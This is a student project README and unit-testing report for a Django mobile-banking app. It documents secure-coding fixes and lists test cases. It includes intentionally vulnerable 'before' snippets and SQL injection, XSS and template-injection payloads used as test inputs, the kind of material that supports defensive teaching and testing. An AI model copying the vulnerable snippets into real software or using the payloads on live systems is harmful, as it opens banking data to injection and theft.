**Laporan Unit Testing dan Pen-Testing TK4 serta Video Demo & Penjelasan bisa dilihat terpisah di directory docs/**

**atau lihat di bawah dokumen TK3 ini**

# Mobile Banking Application - TK3 PKPL

Kelompok Lau Sape Pruy | PKPL26/36

---

## Deskripsi Aplikasi

Aplikasi Mobile Banking berbasis web yang dibangun menggunakan Django 5.x. Sistem ini memungkinkan nasabah melakukan transaksi finansial secara mandiri dan admin bank mengelola akun pengguna.

**Fitur yang diimplementasikan:**
- Autentikasi dan manajemen sesi (login, logout, register)
- Transfer dana antar rekening
- Pembayaran tagihan (Pay Bills)
- Pembelian produk digital (Digital Purchase)
- Lihat saldo dan riwayat transaksi
- Manajemen akun oleh Admin (aktivasi/nonaktivasi, unlock)
- Operasi Teller (buka rekening, deposit)
- Audit log seluruh aktivitas sistem

**Stack teknologi:**
- Framework: Django 5.x (Python)
- Database: SQLite
- Template Engine: Django Templates (auto-escape aktif)
- Auth: Django built-in auth + custom middleware

**Role yang tersedia:** Nasabah, Teller, Admin

---

## Implementasi Secure Coding

### 1. Code Injection Prevention

**Vulnerability yang dimitigasi:** CWE-79 (Cross-Site Scripting), CWE-94 (Code Injection)

**Sebelum (Vulnerable):**
```python
# Render langsung dari request tanpa escape - rentan XSS
def profile_view(request):
    name = request.GET.get('name')
    return HttpResponse(f"<h1>Selamat datang, {name}</h1>")
```

```html
<!-- Filter | safe menonaktifkan auto-escape Django - berbahaya jika dari input user -->
<p>{{ user_input | safe }}</p>
```

**Sesudah (Secure) - Implementasi di kode:**

Django Templates mengaktifkan HTML auto-escape secara default. Semua variabel `{{ var }}` di-encode ke HTML entities sebelum dirender - tidak ada `| safe` yang digunakan pada variabel dari user input di seluruh codebase.

Validasi whitelist regex diterapkan konsisten di seluruh form yang menerima string bebas:

```python
# accounts/forms.py - username (register)
def clean_username(self):
    username = self.cleaned_data['username']
    if not re.match(r'^[A-Za-z0-9_]+$', username):
        raise forms.ValidationError("Username hanya boleh mengandung huruf, angka, dan underscore.")
    return username

# accounts/forms.py - first_name / last_name (profile)
def clean_first_name(self):
    value = self.cleaned_data['first_name']
    if value and not re.match(r'^[A-Za-z\s\-]+$', value):
        raise forms.ValidationError("Nama hanya boleh mengandung huruf, spasi, dan tanda hubung.")
    return value

# transactions/forms.py - destination_account (transfer)
def clean_destination_account(self):
    value = self.cleaned_data['destination_account']
    if not re.match(r'^\d{10,20}$', value):
        raise forms.ValidationError("Nomor rekening harus terdiri dari 10–20 digit angka.")
    return value

# transactions/forms.py - description (transfer)
def clean_description(self):
    value = self.cleaned_data['description']
    if value and not re.match(r'^[A-Za-z0-9\s\.\,\-\_\/\(\)]+$', value):
        raise forms.ValidationError("Keterangan hanya boleh mengandung huruf, angka, spasi, dan tanda baca umum.")
    return value

# transactions/forms.py - biller_name (pay bills)
def clean_biller_name(self):
    value = self.cleaned_data['biller_name']
    if not re.match(r'^[A-Za-z0-9\s\.\,\-\_\&\/]+$', value):
        raise forms.ValidationError("Nama biller hanya boleh mengandung huruf, angka, spasi, dan tanda baca umum.")
    return value

# transactions/forms.py - reference_number (pay bills)
def clean_reference_number(self):
    value = self.cleaned_data['reference_number']
    if not re.match(r'^[A-Za-z0-9\-]+$', value):
        raise forms.ValidationError("Nomor referensi hanya boleh mengandung huruf, angka, dan tanda hubung.")
    return value

# transactions/forms.py - product_detail (purchase)
def clean_product_detail(self):
    value = self.cleaned_data['product_detail']
    if not re.match(r'^[A-Za-z0-9\s\.\-\+]+$', value):
        raise forms.ValidationError("Detail produk hanya boleh mengandung huruf, angka, spasi, titik, hubung, dan plus.")
    return value

# admin_panel/forms.py - username (teller open account)
def clean_username(self):
    value = self.cleaned_data['username']
    if not re.match(r'^[A-Za-z0-9_]+$', value):
        raise forms.ValidationError("Username hanya boleh mengandung huruf, angka, dan underscore.")
    return value
```

Security header `Content-Security-Policy` ditambahkan via `SecurityHeadersMiddleware` sebagai lapisan pertahanan tambahan di sisi browser:

```python
# mobile_banking/middleware.py - baris 27-48
class SecurityHeadersMiddleware:
    def __call__(self, request):
        response = self.get_response(request)
        response['Content-Security-Policy'] = (
            "default-src 'self'; "
            "script-src 'self' https://cdn.tailwindcss.com 'unsafe-inline' 'unsafe-eval'; "
            "style-src 'self' https://fonts.googleapis.com 'unsafe-inline'; "
            "font-src 'self' https://fonts.gstatic.com data:; "
            "img-src 'self' data:;"
        )
        response['Referrer-Policy'] = 'strict-origin-when-cross-origin'
        return response
```

Direktif `'unsafe-inline'` pada `script-src` diperlukan karena penggunaan Tailwind CSS CDN yang membutuhkan konfigurasi inline script (`tailwind.config={...}`). Meskipun ini melemahkan efektivitas CSP sebagai mitigasi XSS browser-side, **lini pertahanan utama tetap berada di lapisan aplikasi**: Django auto-escape pada seluruh template dan validasi allowlist regex di setiap form - keduanya mencegah payload XSS masuk ke database maupun dirender ke halaman.

Header tambahan diaktifkan di `settings.py` bersama CSP:

```python
# mobile_banking/settings.py - baris 78-80
SECURE_CONTENT_TYPE_NOSNIFF = True   # cegah MIME-type sniffing
X_FRAME_OPTIONS = 'DENY'             # cegah clickjacking via iframe
SECURE_BROWSER_XSS_FILTER = True
```

---

### 2. Broken Authentication Mitigation

**Vulnerability yang dimitigasi:** CWE-307 (Brute Force), CWE-384 (Session Fixation), CWE-256 (Plaintext Password Storage)

**Sebelum (Vulnerable):**
```python
# Password disimpan plaintext - siapapun yang bisa baca DB langsung tahu password
def register(request):
    user = User(username=request.POST['username'])
    user.raw_password = request.POST['password']
    user.save()

# Login tanpa lockout dan tanpa regenerasi session - rentan brute force + session fixation
def login_view(request):
    user = User.objects.get(username=request.POST['username'])
    if user.raw_password == request.POST['password']:
        request.session['user_id'] = user.id  # session ID tidak diganti
        return redirect('dashboard')
```

**Sesudah (Secure) - Implementasi di kode:**

Password tidak pernah disimpan plaintext - `User.objects.create_user()` Django secara otomatis meng-hash dengan PBKDF2-SHA256. Tidak ada field `raw_password` di model manapun.

Account lockout dan session fixation prevention di `accounts/views.py`:

```python
# accounts/views.py - baris 22-43
user_obj = User.objects.filter(username=username).first()
if user_obj and user_obj.is_locked:
    messages.error(request, "Akun terkunci. Hubungi administrator.")
    return render(request, 'accounts/login.html', {'form': form})

user = authenticate(request, username=username, password=password)
if user is not None:
    user_obj.failed_login_count = 0
    user_obj.save()
    request.session.cycle_key()                            # cegah session fixation
    login(request, user)
    ...
else:
    if user_obj:
        user_obj.failed_login_count += 1
        if user_obj.failed_login_count >= 5:               # lockout setelah 5x gagal
            user_obj.is_locked = True
        user_obj.save()
    messages.error(request, "Username atau password salah.")
```

`request.session.cycle_key()` juga dipanggil di `register_view` (`accounts/views.py` baris 79) saat akun baru langsung login.

IP-based rate limiting di `mobile_banking/middleware.py` membatasi 10 request login per 60 detik per IP. Data rate limiting disimpan menggunakan Django cache backend berbasis file sehingga **persisten lintas restart server**:

```python
# mobile_banking/middleware.py
class RateLimitMiddleware:
    def __call__(self, request):
        if request.path == '/accounts/login/' and request.method == 'POST':
            ip = _get_client_ip(request)
            cache_key = f'rl_{ip}'
            now = datetime.now().timestamp()
            cutoff = now - _RATE_LIMIT_WINDOW
            attempts = cache.get(cache_key, [])
            attempts = [t for t in attempts if t > cutoff]
            if len(attempts) >= _RATE_LIMIT_MAX:
                return HttpResponse('Too many requests.', status=429)
            attempts.append(now)
            cache.set(cache_key, attempts, _RATE_LIMIT_WINDOW)
        return self.get_response(request)
```

Cache dikonfigurasi di `settings.py` menggunakan `FileBasedCache`:

```python
CACHES = {
    'default': {
        'BACKEND': 'django.core.cache.backends.filebased.FileBasedCache',
        'LOCATION': BASE_DIR / '.cache',
    }
}
```

Session dikonfigurasi dengan cookie aman di `settings.py`:

```python
# mobile_banking/settings.py - baris 72-76
SESSION_COOKIE_HTTPONLY = True    # cookie tidak bisa diakses via JavaScript
SESSION_COOKIE_SECURE = False     # False karena environment development (localhost, tanpa HTTPS)
SESSION_COOKIE_SAMESITE = 'Lax'  # cegah pengiriman cookie pada cross-site request
SESSION_COOKIE_AGE = 1800         # session expired otomatis setelah 30 menit tidak aktif
```

`SESSION_COOKIE_SECURE = False` disengaja untuk environment development di localhost yang tidak menggunakan HTTPS. Pada deployment produksi, nilai ini harus diset `True` agar session cookie hanya dikirim melalui koneksi HTTPS terenkripsi.

Prinsip *least privilege* per role diimplementasikan via decorator `role_required` yang diterapkan di seluruh endpoint sensitif:

```python
# accounts/decorators.py
def role_required(*roles):
    def decorator(view_func):
        @wraps(view_func)
        def _wrapped_view(request, *args, **kwargs):
            if not request.user.is_authenticated:
                return redirect('login')
            if request.user.role not in roles:
                raise PermissionDenied
            return view_func(request, *args, **kwargs)
        return _wrapped_view
    return decorator
```

Setiap endpoint hanya dapat diakses oleh role yang sesuai - nasabah tidak dapat mengakses endpoint teller/admin, dan sebaliknya. Akses tanpa role yang valid menghasilkan HTTP 403.

Password validator aktif untuk memastikan kekuatan password saat registrasi (`settings.py` baris 65-70): minimum 8 karakter, tidak boleh terlalu umum, tidak boleh seluruhnya angka.

---

### 3. CSRF Protection

**Vulnerability yang dimitigasi:** CWE-352 (Cross-Site Request Forgery)

**Sebelum (Vulnerable):**
```html
<form method="POST" action="/transfer/">
    <input name="destination_account" value="">
    <input name="amount" value="">
    <button type="submit">Transfer</button>
</form>
```

```python
@csrf_exempt
def transfer_view(request):
    ...
```

**Sesudah (Secure) - Implementasi di kode:**

`CsrfViewMiddleware` aktif di posisi ke-4 dalam chain middleware (`settings.py` baris 31) dan tidak ada satu pun view yang menggunakan decorator `@csrf_exempt`:

```python
MIDDLEWARE = [
    'django.middleware.security.SecurityMiddleware',
    'django.contrib.sessions.middleware.SessionMiddleware',
    'django.middleware.common.CommonMiddleware',
    'django.middleware.csrf.CsrfViewMiddleware',
    'django.contrib.auth.middleware.AuthenticationMiddleware',
    ...
    'mobile_banking.middleware.RateLimitMiddleware',
    'mobile_banking.middleware.SecurityHeadersMiddleware',
]
```

Setiap form POST di seluruh template menyertakan `{% csrf_token %}`:

```html
<form method="post">
    {% csrf_token %}
    ...
</form>
```

Request POST tanpa token valid ditolak dengan HTTP 403 melalui custom failure view yang dikonfigurasi di `settings.py`:

```python
# mobile_banking/settings.py
CSRF_FAILURE_VIEW = 'mobile_banking.views.csrf_failure'
```

`SESSION_COOKIE_SAMESITE = 'Lax'` berfungsi sebagai lapisan pertahanan tambahan di level browser - browser tidak akan mengirimkan cookie pada cross-site request yang dimulai dari domain lain.

Endpoint logout juga dibatasi hanya menerima method POST untuk mencegah logout CSRF via link GET:

```python
# accounts/views.py
def logout_view(request):
    if request.method == 'POST':
        logout(request)
        return redirect('login')
    return redirect('login')
```

**CORS dikonfigurasi eksplisit menggunakan `django-cors-headers`** (`settings.py`):

```python
CORS_ALLOWED_ORIGINS = []    # tidak ada origin eksternal yang diizinkan
CORS_ALLOW_ALL_ORIGINS = False
```

`CorsMiddleware` dipasang sebelum `CommonMiddleware` di chain middleware agar header CORS dievaluasi sebelum request diproses lebih lanjut. Dengan `CORS_ALLOWED_ORIGINS = []` dan `CORS_ALLOW_ALL_ORIGINS = False`, server secara eksplisit menolak seluruh cross-origin request. Perlindungan cross-origin pada aplikasi ini bersumber dari tiga lapis:

1. `django-cors-headers` dengan `CORS_ALLOWED_ORIGINS = []` → semua cross-origin request ditolak secara eksplisit
2. `CsrfViewMiddleware` memvalidasi token pada setiap request write (POST/PUT/DELETE)
3. `SESSION_COOKIE_SAMESITE = 'Lax'` mencegah cookie dikirim pada top-level cross-site navigation

---

### 4. SQL Injection Prevention

**Vulnerability yang dimitigasi:** CWE-89 (SQL Injection)

**Sebelum (Vulnerable):**
```python
def get_account(request):
    account_number = request.GET.get('account')
    query = "SELECT * FROM transactions_account WHERE account_number = '" + account_number + "'"
    cursor.execute(query)
```

**Sesudah (Secure) - Implementasi di kode:**

Seluruh operasi database menggunakan Django ORM yang menghasilkan parameterized query secara otomatis - tidak ada raw SQL di codebase ini. Operasi transfer menggunakan `@db_transaction.atomic` + `select_for_update()` untuk mencegah race condition:

```python
# transactions/utils.py - baris 14-33
@db_transaction.atomic
def execute_transfer(source_id, destination_number, amount, description):
    source = Account.objects.select_for_update().get(pk=source_id)
    destination = Account.objects.select_for_update().get(account_number=destination_number)
    if source.balance < amount:
        raise ValueError("Saldo tidak mencukupi.")
    source.balance -= amount
    destination.balance += amount
    source.save()
    destination.save()
    return Transfer.objects.create(...)
```

Database-level constraints sebagai last line of defense:

```python
# transactions/models.py - baris 16-18
class Meta:
    constraints = [
        CheckConstraint(check=Q(balance__gte=0), name='balance_non_negative'),
    ]

# transactions/models.py - baris 46-48
class Meta:
    constraints = [
        CheckConstraint(check=Q(amount__gt=0), name='amount_positive'),
    ]
```

Setiap queryset di-scope ke akun milik user yang sedang login untuk mencegah IDOR:

```python
txn_list = Transaction.objects.filter(account=account).order_by('-created_at')
txn = get_object_or_404(Transaction, transaction_id=transaction_id, account__user=request.user)
```

**Catatan - Least Privilege pada Koneksi Database:**

Prinsip *least privilege* pada koneksi database (membatasi izin DB user hanya pada operasi yang diperlukan) **tidak dapat diimplementasikan pada SQLite** karena SQLite tidak memiliki sistem manajemen user dan permission - seluruh akses ke file database bersifat all-or-nothing di level sistem operasi, tanpa mekanisme `GRANT`/`REVOKE` seperti pada PostgreSQL atau MySQL.

Sebagai pengganti, upaya *least privilege* diterapkan di lapisan aplikasi melalui:

- **ORM sebagai satu-satunya antarmuka database** - tidak ada raw SQL yang dieksekusi langsung, sehingga seluruh query divalidasi dan di-escape oleh Django ORM sebelum dikirim ke database.
- **Queryset scoping per user** - setiap query di-filter berdasarkan `account__user=request.user` sehingga satu user tidak dapat mengakses data milik user lain, meskipun secara teknis database dapat diakses tanpa batasan.
- **Database-level `CheckConstraint`** - constraint di level schema (`balance >= 0`, `amount > 0`) memastikan integritas data bahkan jika ada query yang lolos dari validasi aplikasi.

Pada deployment produksi dengan database engine yang mendukung manajemen user (PostgreSQL/MySQL), konfigurasi least privilege yang direkomendasikan adalah membatasi DB user hanya pada izin `SELECT`, `INSERT`, `UPDATE` pada tabel yang relevan, tanpa izin `DROP`, `ALTER`, atau `CREATE`.

---

## Screenshot Aplikasi

### Halaman Login
![Halaman Login](docs/UI/login.png)

### Dashboard Nasabah
![Dashboard Nasabah](docs/UI/dashboard.png)

### Form Transfer Dana
![Form Transfer Dana](docs/UI/transfer.png)

### Halaman Account Lockout (setelah 5x gagal login)
![Account Lock](docs/UI/account%20lock.png)

### Error 403 - CSRF Token Invalid
![403 Error](docs/UI/403%20error.png)

### Panel Admin
![Panel Admin](docs/UI/admin.png)

### Panel Admin (Detail)
![Panel Admin 2](docs/UI/admin2.png)

---

## Hasil Test Case

| TC-ID | Kategori | Status |
|---|---|---|
| TC-SQLi-01 | SQL Injection | PASSED |
| TC-SQLi-02 | SQL Injection | PASSED |
| TC-SQLi-03 | SQL Injection | PASSED |
| TC-SQLi-04c | SQL Injection | PASSED |
| TC-CI-01 | Code Injection | PASSED |
| TC-CI-02 | Code Injection | PASSED |
| TC-CI-03 | Code Injection | PASSED |
| TC-CI-04c | Code Injection | PASSED |
| TC-BA-01 | Broken Authentication | PASSED |
| TC-BA-02 | Broken Authentication | PASSED |
| TC-BA-03 | Broken Authentication | PASSED |
| TC-BA-04 | Broken Authentication | PASSED |
| TC-BA-05 | Broken Authentication | PASSED |
| TC-CSRF-01 | CSRF Protection | PASSED |
| TC-CSRF-02 | CSRF Protection | PASSED |
| TC-CSRF-03 | CSRF Protection | PASSED |
| TC-CSRF-04c | CSRF Protection | PASSED |

Screenshot dan log hasil pengujian per TC disimpan di `docs/test-results/<TC-ID>/`.

### Hasil pytest
![pytest](docs/test-results/pytest/pytest.png)
---

## Instalasi & Menjalankan Aplikasi

1. Clone repositori:
```bash
   git clone <repo-url>
   cd PKPL26_36_LauSapePruy
```

2. Buat dan aktifkan virtual environment:
```bash
   python -m venv venv
   # Windows
   venv\Scripts\activate
   # macOS/Linux
   source venv/bin/activate
```

3. Install dependencies:
```bash
   pip install -r requirements.txt
```

4. Buat file `.env` di root project:
SECRET_KEY=your-secret-key-here
DEBUG=True

5. Jalankan migrasi database:
```bash
   python manage.py migrate
```

6. Jalankan development server:
```bash
   python manage.py runserver
```

7. Akses aplikasi di `http://127.0.0.1:8000/accounts/login/`

**Menjalankan automated tests:**
```bash
pytest
```

Link Youtube Video TK3: https://youtu.be/hd_i8Off0vw




# Laporan Unit Testing
## Mobile Banking Application — PKPL26/Kelompok 36 (LauSapePruy)

---

## 1. Pendahuluan

Laporan ini mendokumentasikan proses dan hasil unit testing yang dilakukan terhadap aplikasi Mobile Banking sebagai bagian dari Tugas 4 mata kuliah Pengantar Keamanan Perangkat Lunak. Testing difokuskan pada empat kategori ancaman keamanan yang sudah diimplementasikan pada Tugas 3, yaitu:

- **SQL Injection Prevention**
- **Code Injection Prevention** (termasuk XSS dan SSTI)
- **CSRF Protection**
- **Broken Authentication Mitigation**

---

## 2. Metodologi

### Framework dan Tools
- **pytest** versi 9.0.3 dengan plugin **pytest-django** versi 4.12.0
- **Django Test Client** untuk simulasi HTTP request ke view
- **Database pengujian**: SQLite in-memory (dibuat ulang per sesi test, tidak menyentuh database produksi)

### Pendekatan Testing
Testing dilakukan di dua level:

1. **Unit test murni** — menguji fungsi/kelas secara terisolasi tanpa database, seperti form validation (`is_valid()`), password validator, decorator, dan konfigurasi settings.
2. **Integration test ringan** — menggunakan `django.test.Client` untuk mengirim HTTP request ke view dan memverifikasi respons, status code, dan efek samping di database (jumlah transaksi, nilai field, dsb).

### Struktur File Test
| File | App | Fokus |
|------|-----|-------|
| `accounts/tests.py` | accounts | Broken Auth, Code Injection (form), CSRF (auth endpoints) |
| `transactions/tests.py` | transactions | SQL Injection, Code Injection (form & template), CSRF (transaksi) |
| `admin_panel/tests.py` | admin_panel | SQL Injection (admin form), Role-based Access, CSRF (admin endpoints) |

### Cara Menjalankan

```bash
# Aktifkan venv dahulu
venv\Scripts\activate   # Windows
# atau
source venv/bin/activate  # Linux/Mac

# Jalankan semua test
pytest

# Jalankan per file
pytest accounts/tests.py
pytest transactions/tests.py
pytest admin_panel/tests.py

# Output verbose
pytest -v
```

---

## 3. Test Cases per Kategori

### 3.1 SQL Injection Prevention

SQL injection dicegah melalui dua mekanisme utama: (1) validasi allowlist regex pada semua field yang menerima input teks bebas, dan (2) penggunaan Django ORM secara eksklusif sehingga semua query otomatis terparameterisasi.

| Test ID | Fungsi yang Diuji | Skenario | Ekspektasi |
|---------|-------------------|----------|------------|
| UT-SQLi-01 | `TransferForm.clean_destination_account` | Input `' OR '1'='1` pada nomor rekening | Form invalid, field error |
| UT-SQLi-02 | `TransferForm.clean_destination_account` | Input `1' UNION SELECT username,password FROM accounts_user--` | Form invalid, field error |
| UT-SQLi-03 | `TransferForm.clean_destination_account` | Input `1111111111'; DROP TABLE transactions_account;--` | Form invalid, field error |
| UT-SQLi-04 | `TransferForm.clean_destination_account` | Input `1111111111 OR 1=1` | Form invalid, field error |
| UT-SQLi-05 | `TransferForm.clean_destination_account` | Input `1234567890` (10 digit valid) | Form valid |
| UT-SQLi-06 | `TransferForm.clean_description` | Input `valid'; DROP TABLE--` | Form invalid, field error |
| UT-SQLi-07 | `transfer_view` (end-to-end) | POST dengan payload SQLi di destination_account | HTTP 200, nol Transfer tersimpan |
| UT-SQLi-08 | `view_history_view` | GET dengan `?q=... UNION SELECT...` | HTTP 200, tidak ada error |
| UT-SQLi-09 | `execute_transfer` | Transfer normal dengan amount Decimal | Transfer berhasil, saldo terpotong benar |
| UT-SQLi-10 | `OpenAccountForm.clean_username` | Input `admin' OR '1'='1` | Form invalid |
| UT-SQLi-11 | `OpenAccountForm.clean_username` | Input `admin'; DROP TABLE accounts_user;--` | Form invalid |
| UT-SQLi-12 | `DepositForm.clean_account_number` | Input `1111111111' OR '1'='1` | Form invalid |
| UT-SQLi-13 | `deposit_view` (end-to-end) | POST dengan payload SQLi di account_number | HTTP 200, nol deposit tersimpan |
| UT-SQLi-14 | Queryset scoping (IDOR) | User A mengakses history User B | Data user B tidak muncul |
| UT-SQLi-15 | `transaction_detail_view` (IDOR) | User A mengakses UUID transaksi User B | HTTP 404 |
| UT-SQLi-16 | DB `CheckConstraint` | Paksa simpan balance -1 via ORM langsung | `IntegrityError` |

---

### 3.2 Code Injection Prevention (XSS & SSTI)

Code injection — khususnya Cross-Site Scripting (XSS) dan Server-Side Template Injection (SSTI) — dicegah melalui validasi allowlist regex di layer form Django dan HTML auto-escape bawaan Django Template Engine.

| Test ID | Fungsi yang Diuji | Skenario | Ekspektasi |
|---------|-------------------|----------|------------|
| UT-CI-01 | `RegisterForm.clean_username` | Input `<script>alert(1)</script>` | Form invalid, field error |
| UT-CI-02 | `RegisterForm.clean_username` | Input `"><img src=x onerror=alert(1)>` | Form invalid, field error |
| UT-CI-03 | `RegisterForm.clean_username` | Input `user name with space` | Form invalid (spasi tidak diizinkan) |
| UT-CI-04 | `RegisterForm.clean_username` | Input `valid_User_123` | Form valid |
| UT-CI-05 | `UpdateProfileForm.clean_first_name` | Input `<script>alert(1)</script>` | Form invalid |
| UT-CI-06 | `UpdateProfileForm.clean_first_name` | Input `Bobby; DROP TABLE--` | Form invalid |
| UT-CI-07 | `UpdateProfileForm.clean_last_name` | Input `<script>alert(1)</script>` | Form invalid |
| UT-CI-08 | `UpdateProfileForm` | Input `Justin Pratama-Dwi` | Form valid |
| UT-CI-09 | `TransferForm.clean_description` | Input `<script>alert(1)</script>` | Form invalid |
| UT-CI-10 | `TransferForm.clean_description` | Input `{{7*7}}` (SSTI) | Form invalid |
| UT-CI-11 | `TransferForm.clean_description` | Input `{%import os%}` (SSTI) | Form invalid |
| UT-CI-12 | `TransferForm.clean_description` | Input `Bayar makan siang (kantor) - meja 5/A.` | Form valid |
| UT-CI-13 | `PayBillsForm.clean_biller_name` | Input `<script>alert(1)</script>` | Form invalid |
| UT-CI-14 | `PayBillsForm.clean_biller_name` | Input `PLN Postpaid & Co.` | Form valid |
| UT-CI-15 | `PayBillsForm.clean_reference_number` | Input `<script>` | Form invalid |
| UT-CI-16 | `PayBillsForm.clean_reference_number` | Input `ref with space` | Form invalid |
| UT-CI-17 | `PurchaseForm.clean_product_detail` | Input `<script>alert(1)</script>` | Form invalid |
| UT-CI-18 | `PurchaseForm.clean_product_detail` | Input `Telkomsel 5GB 30-hari` | Form valid |
| UT-CI-19 | `PurchaseForm.product_type` | Input `malware` (di luar choices) | Form invalid |
| UT-CI-20 | `transfer_view` (end-to-end) | POST dengan XSS di description | Transfer tidak tersimpan, DB bersih |
| UT-CI-21 | Template auto-escape — history | Inject `<script>` ke DB langsung, render view | Tag `<script>` tidak muncul di HTML, ter-escape ke `&lt;script&gt;` |
| UT-CI-22 | Template auto-escape — SSTI | Inject `{{7*7}}` ke DB, render history | `>49<` tidak muncul di response |
| UT-CI-23 | Template auto-escape — login | POST username berisi `<script>`, render halaman | Payload tidak di-render mentah |
| UT-CI-24 | `SecurityHeadersMiddleware` — CSP | GET ke halaman mana pun | Header `Content-Security-Policy: default-src 'self'` ada |
| UT-CI-25 | `SecurityHeadersMiddleware` — Referrer | GET ke halaman mana pun | `Referrer-Policy: strict-origin-when-cross-origin` |
| UT-CI-26 | Django setting — X-Frame-Options | GET ke halaman mana pun | `X-Frame-Options: DENY` |
| UT-CI-27 | Django setting — MIME sniffing | GET ke halaman mana pun | `X-Content-Type-Options: nosniff` |
| UT-CI-28 | `OpenAccountForm.clean_username` | Input `<script>alert(1)</script>` | Form invalid |
| UT-CI-29 | `DepositForm.clean_account_number` | Input `<script>` | Form invalid |
| UT-CI-30 | Template auto-escape — audit log | Inject detail `<script>` ke AuditLog, render view | Payload di-escape, tidak dieksekusi |

---

### 3.3 CSRF Protection

CSRF dicegah melalui `CsrfViewMiddleware` yang aktif di seluruh middleware chain dan penggunaan `{% csrf_token %}` di semua form POST. Tidak ada satu pun view yang memakai `@csrf_exempt`.

| Test ID | Endpoint yang Diuji | Skenario | Ekspektasi |
|---------|---------------------|----------|------------|
| UT-CSRF-01 | `POST /accounts/login/` | Request POST tanpa CSRF token | HTTP 403 |
| UT-CSRF-02 | `POST /accounts/register/` | Request POST tanpa CSRF token | HTTP 403 |
| UT-CSRF-03 | `POST /accounts/logout/` | Request POST tanpa CSRF token saat sudah login | HTTP 403, session tetap ada |
| UT-CSRF-04 | `POST /accounts/profile/` | Request POST tanpa CSRF token | HTTP 403 |
| UT-CSRF-05 | `POST /transfer/` | Request POST tanpa CSRF token | HTTP 403, nol Transfer tersimpan |
| UT-CSRF-06 | `POST /pay-bills/` | Request POST tanpa CSRF token | HTTP 403, nol BillPayment tersimpan |
| UT-CSRF-07 | `POST /purchase/` | Request POST tanpa CSRF token | HTTP 403, nol DigitalPurchase tersimpan |
| UT-CSRF-08 | Custom CSRF failure view | Trigger CSRF failure | Response HTTP 403 dari `mobile_banking.views.csrf_failure` |
| UT-CSRF-09 | `GET /transfer/` | GET request (tidak butuh CSRF) | HTTP 200 normal |
| UT-CSRF-10 | `POST /admin-panel/users/<id>/unlock/` | POST tanpa CSRF token, admin login | HTTP 403, user tetap terkunci |
| UT-CSRF-11 | `POST /admin-panel/teller/open-account/` | POST tanpa CSRF token | HTTP 403 |
| UT-CSRF-12 | `POST /admin-panel/teller/deposit/` | POST tanpa CSRF token | HTTP 403, nol deposit tersimpan |
| UT-CSRF-13 | Settings — middleware | Cek `CsrfViewMiddleware` ada di `MIDDLEWARE` | Ada di list |
| UT-CSRF-14 | Settings — CORS | `CORS_ALLOWED_ORIGINS` dan `CORS_ALLOW_ALL_ORIGINS` | `[]` dan `False` |
| UT-CSRF-15 | Settings — failure view | `CSRF_FAILURE_VIEW` | `'mobile_banking.views.csrf_failure'` |
| UT-CSRF-16 | `GET /accounts/logout/` | Logout via GET | Session tidak terhapus (logout butuh POST) |

---

### 3.4 Broken Authentication Mitigation

Broken authentication diatasi melalui kombinasi: password hashing PBKDF2-SHA256, account lockout setelah 5 kali gagal, session fixation prevention, IP-based rate limiting, dan penerapan prinsip least privilege via `@role_required`.

| Test ID | Fungsi yang Diuji | Skenario | Ekspektasi |
|---------|-------------------|----------|------------|
| UT-BA-01 | `User.objects.create_user` | Cek field `password` setelah registrasi | Dimulai dengan `pbkdf2_sha256`, tidak mengandung plaintext |
| UT-BA-02 | `login_view` | Login dengan kredensial benar | HTTP 302 ke `/dashboard/`, `SESSION_KEY` ada di session |
| UT-BA-03 | `login_view` | Login dengan password salah | HTTP 200, tidak ada session, tampil pesan error |
| UT-BA-04 | `login_view` | Login dengan username yang tidak ada | HTTP 200, pesan sama (tidak bocorkan keberadaan user) |
| UT-BA-05 | `login_view` + `User.is_locked` | 5 kali login salah berturut-turut | `is_locked=True`, `failed_login_count >= 5` |
| UT-BA-06 | `login_view` — lockout | Login dengan password benar tapi akun terkunci | HTTP 200, tidak ada session, tampil pesan "Akun terkunci" |
| UT-BA-07 | `login_view` — reset count | Login berhasil setelah sebelumnya gagal | `failed_login_count` kembali ke 0 |
| UT-BA-08 | `request.session.cycle_key()` — login | Cek session key sebelum dan sesudah login | Session key berubah (anti session fixation) |
| UT-BA-09 | `request.session.cycle_key()` — register | Cek session key sebelum dan sesudah register | Session key berubah |
| UT-BA-10 | `logout_view` | Logout lalu akses halaman protected | HTTP 302 redirect ke login |
| UT-BA-11 | `login_required` / redirect | Akses dashboard tanpa login | HTTP 302 ke `/accounts/login/` |
| UT-BA-12 | `RateLimitMiddleware` | 10x POST ke `/accounts/login/` dari IP yang sama | Request ke-11 mendapat HTTP 429 |
| UT-BA-13 | `RateLimitMiddleware` — XFF | 10x POST dengan header `X-Forwarded-For` yang sama | Request ke-11 mendapat HTTP 429 |
| UT-BA-14 | Session cookie `HttpOnly` | Cek cookie setelah login | Flag `httponly` aktif |
| UT-BA-15 | Settings — `SameSite` | Cek `SESSION_COOKIE_SAMESITE` | `'Lax'` |
| UT-BA-16 | Settings — session age | Cek `SESSION_COOKIE_AGE` | `1800` detik |
| UT-BA-17 | `validate_password` | Password 4 karakter | `ValidationError` |
| UT-BA-18 | `validate_password` | Password `'password'` (terlalu umum) | `ValidationError` |
| UT-BA-19 | `validate_password` | Password `'12345678901'` (all numeric) | `ValidationError` |
| UT-BA-20 | `validate_password` | Password `'Tr0ub4dor&3Squiggle'` | Lolos tanpa error |
| UT-BA-21 | `AuditLog` — login sukses | Login berhasil | Record `LOGIN_SUCCESS` tersimpan |
| UT-BA-22 | `AuditLog` — login gagal | Login gagal | Record `LOGIN_FAILED` tersimpan |
| UT-BA-23 | `@role_required('admin')` | Nasabah akses halaman admin | HTTP 403 |
| UT-BA-24 | `@role_required('admin')` | Anonymous akses halaman admin | HTTP 302 ke login |
| UT-BA-25 | `@role_required('teller')` | Admin akses halaman teller | HTTP 403 |
| UT-BA-26 | `@role_required('teller')` | Nasabah akses halaman teller | HTTP 403 |
| UT-BA-27 | `@role_required('nasabah')` | Teller akses endpoint transfer nasabah | HTTP 403 |
| UT-BA-28 | `unlock_user_view` | Admin unlock user yang terkunci via POST | `is_locked=False`, `failed_login_count=0` |
| UT-BA-29 | `unlock_user_view` | Cek AuditLog setelah unlock | Record `UNLOCK_USER` tersimpan |
| UT-BA-30 | `unlock_user_view` — GET | Admin hit endpoint unlock via GET | User tetap terkunci |
| UT-BA-31 | `register_view` | Registrasi user baru | User tersimpan dengan `role='nasabah'`, Account terbuat |
| UT-BA-32 | `role_required` decorator | Cek decorator mengembalikan callable | Callable |

---

## 4. Hasil Pengujian

```
========================= test session results ==========================
platform win32 -- Python 3.13.1, pytest-9.0.3, pluggy-1.6.0
django: version: 5.2.13, settings: mobile_banking.settings

collected 132 items

accounts/tests.py    .....................................(41 tests)
